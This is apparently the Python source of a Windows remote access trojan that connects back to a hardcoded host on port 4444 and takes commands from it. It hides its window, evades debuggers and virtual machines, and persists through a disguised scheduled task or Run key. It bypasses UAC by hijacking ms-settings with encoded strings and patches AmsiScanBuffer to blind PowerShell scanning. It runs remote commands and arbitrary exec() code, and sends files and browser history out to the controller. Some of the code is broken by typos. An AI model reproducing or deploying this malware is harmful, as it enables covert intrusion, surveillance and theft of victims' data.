# you think you're better then me
import shlex
import os
import shutil
import time
import sys
host = "192.168.178.168"
port = 4444


history_file = os.path.expanduser("~\\AppData\\Local\\Microsoft\\Windows\\History\\History.IE")
chrome_history_file = os.path.expanduser("~\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\History")
firefox_history_file = os.path.expanduser("~\\AppData\\Local\\Mozilla\\Firefox\\Profiles\\*.default\\places.sqlite")
edge_history_file = os.path.expanduser("~\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\History")
opera_history_file = os.path.expanduser("~\\AppData\\Local\\Opera Software\\Opera GX\\User Data\\Default\\History")
brave_history_file = os.path.expanduser("~\\AppData\\Local\\BraveSoftware\\Brave-Browser\\User Data\\Default\\History")
vivaldi_history_file = os.path.expanduser("~\\AppData\\Local\\Vivaldi\\User Data\\Default\\History")

def hide_window():
    win32console = __import__("win32console")
    win32gui = __import__("win32gui")
    win32 = __import__("win32")
    window = win32console.GetConsoleWindow()
    win32gui.ShowWindow(window, 0)
#no one is better then me

def connection():
    try:
        socket = __import__("socket")

        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.connect((host, port))
        return server
    except Exception as e:
        print(f"error in connection {str(e)}")


def anti_debug():
    psutil = __import__("psutil")
    sys = __import__("sys")
    os = __import__("os")
    time = __import__("time")
    random = __import__("random")
    blocked = {
        "x64dbg", "x32dbg", "ida64", "ida",
        "ghidrarun", "hopper", "binaryninja",
        "ollydbg", "cutter", "radare2"
    }
    suspicious_prefixes = ("cheat", "melonloader")
    for proc in psutil.process_iter(["name"]):
        try:
            pname = proc.info.get("name", "").lower()
            pname, _ = os.path.splitext(pname)

            if pname in blocked or pname.startswith(suspicious_prefixes):
                time.sleep(random.uniform(1, 5))
                sys.exit()

        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue
def timing_sleep_check():
        time = __import__("time")
        os = __import__("os")
        start = time.time()
        time.sleep(2)
        end = time.time()

        delta = end - start
        if delta < 1.8:
            os._exit(1)   

#you made me believe i was to become the green ninja
def timing_loop_check():
        time = __import__("time")
        os = __import__("os")

        start = time.perf_counter()
        for _ in range(10**6):
            pass

        end = time.perf_counter()

        delta = end - start
        if delta > 0.2:
            os._exit(1)                 

                
#now i am the green        
    

def timing_gpc_check():
    ctypes = __import__("ctypes")
    os = __import__("os")
    kernel32 = ctypes.windll.kernel32
    qpc = ctypes.c_longlong()
    freq = ctypes.c_longlong()

    kernel32.QueryPerformanceFrequency(ctypes.byref(freq))

    kernel32.QueryPerformanceCounter(ctypes.byref(qpc))
    start = qpc.value

    for _ in range(10**6):
        pass

    kernel32.QueryPerformanceCounter(ctypes.byref(qpc))
    end = qpc.value

    elapsed = (end - start) / freq.value
    if elapsed > 0.2:
        os._exit(1)
#dont understand your greatest success?
#Your student bacame your greatest failure?
def is_sandbox():
    psutil = __import__("psutil")
    sys = __import__("sys")
    time = __import__("time")
    random = __import__("random")
    for proc in psutil.process_iter(["name"]):        
        sandbox = proc.info.get("name", "").lower()
        if sandbox in [
                "vmtoolsd.exe", "vmwaretray.exe", "vmwareuser.exe", "vmacthlp.exe", "VGAuthService.exe", "vm3dservice.exe", "VBoxService.exe", "VBoxTray.exe", "VBoxControl.exe", "VBoxClient.exe", "vmcompute.exe", "vmwp.exe", "vmicrdv.exe", "vmictimeprovider.exe", "vmicheartbeat.exe", "vmicvss.exe", "vmicsvc.exe", "vmicshutdown.exe"
            ]:
            time.sleep(random.uniform(5, 60))
            sys.exit()
#i AM the green ninja you made me believe
def task_schedular():
    try:
        os = __import__("os")
        subprocess = __import__("subprocess")

        task_name = "SystemRecoveryTool"
        file_path = os.path.abspath("test.py")

        command = [
            "schtask",
            "/Create",
            "/SC", "ONLOGON",
            "/TN", task_name,
            "/TR", f'"{file_path}"',
            "/RL", "HIGHEST",
            "/F" 
        ]

    except PermissionError:
        try:
            import os
            import winreg
            import subprocess

            key_path = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
            name = "SystemRecoveryHelper"

            try:
                key = winreg.OpenKeyEx(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)
                current_file_path = os.path.join(os.getcwd, "test.exe")
                winreg.SetValueEx(key, name, 0, winreg.REG_SZ, current_file_path)
                winreg.CloseKey(key)
            except Exception as e:
                print(f"error in reg pers{str(e)}")

        except Exception as e:
            print(f"error in imports reg{str(e)}")
#You can only save those who want to be saved
def UAC(server):
    import subprocess
    import os
    import winreg
    import base64
    import time
    reg_path = base64.b64decode("U29mdHdhcmVcQ2xhc3Nlc1xtcy1zZXR0aW5nc1xTaGVsbFxPcGVuXGNvbW1hbmQ=").decode()
    payload_a = os.path.join(os.getcwd())
    file_name = base64.b64decode("dGVzdC5leGU=").decode()
    payload_path = os.path.join(os.getcwd(), file_name)

    try:
        with winreg.CreateKey(winreg.HKEY_CURRENT_USER, reg_path) as key:
            try:
                winreg.SetValueEx(key, None, 0, winreg.REG_SZ, payload_path)
                winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")

            except Exception as e:
                print(f"{str(e)}")

        time.sleep(4)
        subprocess.Popen([r"C:\Windows\System32\fodgelper.exe"], shell=False)
        time.sleep(6)

        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, reg_path)
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, 'Software\Classes\ms-settings\Shell\Open')
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, 'Software\Classes\ms-settings\Shell')
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, 'Software\Classes\ms-settings')
    except PermissionError:
        pass
    except Exception as e:
        print(f"error in UAC b{str(e)}")
        server.send(f"{str(e)}".encode())


def main(server):
    import socket
    while True:
        try:
            cmd = server.recv(4096).decode()

            if cmd.startswith("cd"):
                change_directory(cmd, server)

            elif cmd.startswith("ls"):
                list_directory(server)

            elif cmd.startswith("del"):
                delete(cmd, server)

            elif cmd.startswith("rename"):
                args = shlex.split(cmd)
                if len(args) < 3:
                    server.send(b"usage: <old> <new>")
                    continue
                old_name, new_name = args[1], args[2]
                rename(old_name, new_name, server)
            
            elif cmd.startswith("shell"):
                args = shlex.split(cmd)
                command = args[1]
                reverse(command, server)
            
            elif cmd.startswith("ext"):
                extern_code = cmd[4:].strip()
                external_code_execution(extern_code, server)
            
            elif cmd.startswith("cat"):
                file_to_cat = cmd[4:].strip()
                cat_file(file_to_cat, server)

            elif cmd.startswith("history"):
                history(server) 
            
            
            else:
                server.send(b"command not found")
        except Exception as e:
            server.send(f"{str(e)}".encode())
            continue

def change_directory(cmd, server):
    import os
    import socket
    directory = cmd[2:].strip()

    if directory.startswith("~"):
        expandedpath = os.path.expanduser(directory)
        if os.path.exists(expandedpath):
            try:
                os.chdir(expandedpath)
                server.send(b"changed path")
            except Exception as e:
                print(f"{str(e)}".encode())
        else:
            server.send(b"path doesnt exist")

    else:
        if os.path.exists(directory): 
            try:
                os.chdir(directory)
                server.send(b"changed directory")
            except Exception as e:
                server.send(f"{str(e)}".encode())
        else:
            server.send(b"Directory not found")

def list_directory(server):
    import os
    try:
        listed = os.listdir()
        msg = "\n".join(listed).encode()
        server.sendall(msg)
    except Exception as e:
        server.send(f"{str(e)}".encode())

def delete(cmd, server):
    os = __import__("os")
    try:
        args = shlex.split(cmd)
        if len(args) < 2:
            server.send(b"usage: del <filename>")
            return

        target = args[1]

        if os.path.exists(target):
            try:
                os.remove(target)
                server.send(b"deleted file")
            except Exception as e:
                server.send(f"{str(e)}".encode())
        else:
            server.send(b"file doesnt exist")
    except Exception as e:
        server.send(f"{str(e)}".encode())


def rename(old_name, new_name, server):
    import os

    if os.path.exists(old_name):
        try:
            os.rename(old_name, new_name)
            server.send(b"renamed file")
        except Exception as e:
            server.send(f"{str(e)}".encode())
    else:
        server.send(b"file doesnt exist")

def history(server):
    socket = __import__("socket")
    tempfile = __import__("tempfile")
    webbrowser = __import__("webbrowser")
    sqlite3 = __import__("sqlite3")
    os = __import__("os")

    browsers = {
        "chrome": chrome_history_file,
        "edge": edge_history_file,
        "opera": opera_history_file,
        "brave": brave_history_file,
    }
    search_history(browsers)



def reverse(command, server):
    import subprocess
    import ctypes
    import struct
    import os
    import time
    import sys
    from ctypes import wintypes

    def reverse():
        global CREATE_SUSPENDED
        CREATE_SUSPENDED = 0x00000004
        PAGE_EXECECUTE_READWRITE = 0x40
        PROCESS_ALL_ACCESS = 0x1F0FFF

    patch = b"\x31\xc0\xc3"

    class PROCESS_INFORMATION(ctypes.Structure):
            _fields_ = [
                ("hprocess", wintypes.HANDLE),
                ("hThread", wintypes.HANDLE),
                ("dwProcessId", wintypes.HANDLE),
                ("dwThreadId", wintypes.HANDLE),
            ]

    class STARTUPINFO(ctypes.Structure):
            _fields_ = [
                ("cb", wintypes.DWORD),
                ("lpReserved", wintypes.LPWSTR),
                ("lpDesktop", wintypes.LPWSTR),
                ("lpTitle", wintypes.LPWSTR),
                ("dwX", wintypes.DWORD),
                ("dwY", wintypes.DWORD),
                ("dwXSize", wintypes.DWORD),
                ("dwYSize", wintypes.DWORD),
                ("dwXCountChars", wintypes.DWORD),
                ("dwYCountChars", wintypes.DWORD),
                ("dwFillAttribute", wintypes.DWORD),
                ("dwFlags", wintypes.DWORD),
                ("wShowWindow", wintypes.WORD),
                ("cbReserved2", wintypes.WORD),
                ("lpReserved2", wintypes.WORD),
                ("hStdInput", wintypes.HANDLE),
                ("hStdOutput", wintypes.HANDLE),
                ("hStdError", wintypes.HANDLE),
            ]    

    startupinfo = STARTUPINFO()
    startupinfo.cb = ctypes.sizeof(startupinfo)
    processinfo = PROCESS_INFORMATION()

    command2 = f'powershell -NoLogo -NoProfile -ExecutionPolicy Bypass -Command "{command}"'

    success = ctypes.windll.kernel32.CreateProcessW(
        None,
        command2,
        None,
        None,
        False,
        CREATE_SUSPENDED,
        None,
        None,
        ctypes.byref(startupinfo),
        ctypes.byref(processinfo)
    )    

    if not success:
        print("Error while starting powershell")
        sys.exit(1)

    time.sleep(2)

    hprocess = processinfo.hProcess

    hMods = (wintypes.HMODULE * 1024)()
    cbNeeded = wintypes.DWORD
    psapi = ctypes.WinDLL("Psapi.dll")
    psapi.EnumProcessModules(hprocess, hMods, ctypes.sizeof(hMods), ctypes.byref(cbNeeded))

    amsi_addr = None
    for i in range(int(cbNeeded.value / ctypes.sizeof(wintypes.HMODULE))):
        modname = ctypes.create_unicode_buffer(260)
        psapi.GetModuleBaseNameW(hprocess, hMods[i], modname, ctypes.sizeof(modname))

        if modname.lower() == "amsi.dll":
            amsi_addr = hMods[i]
            break

    if not amsi_addr:
        print("Didnt found needed dll")
        time.sleep(3)
        sys.exit()

    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    GetProcAddress = kernel32.GetProcAddress
    GetModuleHandleW = kernel32.GetModuleHandleW

    local_amsi = ctypes.windll.kernel32.GetModuleHandleW("amsi.dll")
    local_func = ctypes.windll.kernel32.GetProcAddress(local_amsi, "AmsiScanBuffer")

    offset = local_func - local_amsi
    remote_func = ctypes.c_void_p(amsi_addr).value + offset

    written = ctypes.c_size_t()
    oldProtect = ctypes.c_ulong()
    ctypes.windll.kernel32.VirtualProtectEx(
        hprocess,
        remote_func,
        len(patch),
        0x40,
        ctypes.byref(oldProtect)
    )
    ctypes.windll.kernel32.WriteProcessMemory(
        hprocess,
        remote_func,
        patch,
        len(patch),
        ctypes.byref(written)
    )

    ctypes.windll.kernel32.VirtualProtectEx(
        hprocess,
        remote_func,
        len(patch),
        oldProtect.value,
        ctypes.byref(ctypes.c_ulong())
    )
    ctypes.windll.kernel32.ResumeThread(processinfo.hThread) 



def external_code_execution(extern_code, server):
    try:
        exec(extern_code)
        server.send(b"Executed server")
    except Exception as e:
        server.send(f"{str(e)}".encode())

def cat_file(file_to_cat, server):
    os = __import__("os")

    try:
        if os.path.exists(file_to_cat):
            with open (file_to_cat, "r") as f:
                content = f.read()
                server.send(content.encode())
        else:
            server.send("These file doesnt exist")
    except Exception as e:
        server.send(f"{str(e)}".encode())


def search_history(browser):
        import sqlite3
        import tempfile
        try:
            for name, path in browser.items():
                if os.path.exists(path):
                    try:
                        temp_history = os.path.join(tempfile.gettempdir(), f"{name}_history.sqlite")
                        shutil.copy2(path, temp_history)

                        try:
                            conn = sqlite3.connect(temp_history)
                            cursor = conn.cursor()
                            cursor.execute("""SELECT url, title, visit_count,
                            datetime((last_visit_time/1000000)-11644473600, 'unixepoch') as last_visited
                            FROM urls
                            ORDER by last_visited desc
                            LIMIT 20;
                            """)

                            rows = cursor.fetchall()

                            for row in rows:
                                try:
                                    url, title, count, last_visited = row
                                    msg = (
                                        f"\n[history entry]\n"
                                        f"URL: {url}\n"
                                        f"Title: {title}\n"
                                        f"Count: {count}\n"
                                        f"last visited: {last_visited}"
                                        f"{'-'*40}"
                                    )
                                    server.sendall(msg.encode())
                                except Exception as e:
                                    server.send(f"error in row {str(e)}".encode())
                        except Exception as e:
                            server.send(f"Error in selection: {str(e)}".encode())
                    except Exception as e:
                        server.send(f"Error in copying tempfile: {str(e)}".encode())
                    finally:
                        if os.path.exists(temp_history):
                            os.remove(temp_history)
        except Exception as e:
            server.send(f"Error in name and path: {str(e)}") 



if __name__ == "__main__":
    hide_window()
    anti_debug()
    timing_gpc_check()
    timing_loop_check()
    timing_sleep_check()
    task_schedular()
    server = connection()
    if server:
        UAC(server)
        main(server)
    else:
        time.sleep(10)
        sys.exit()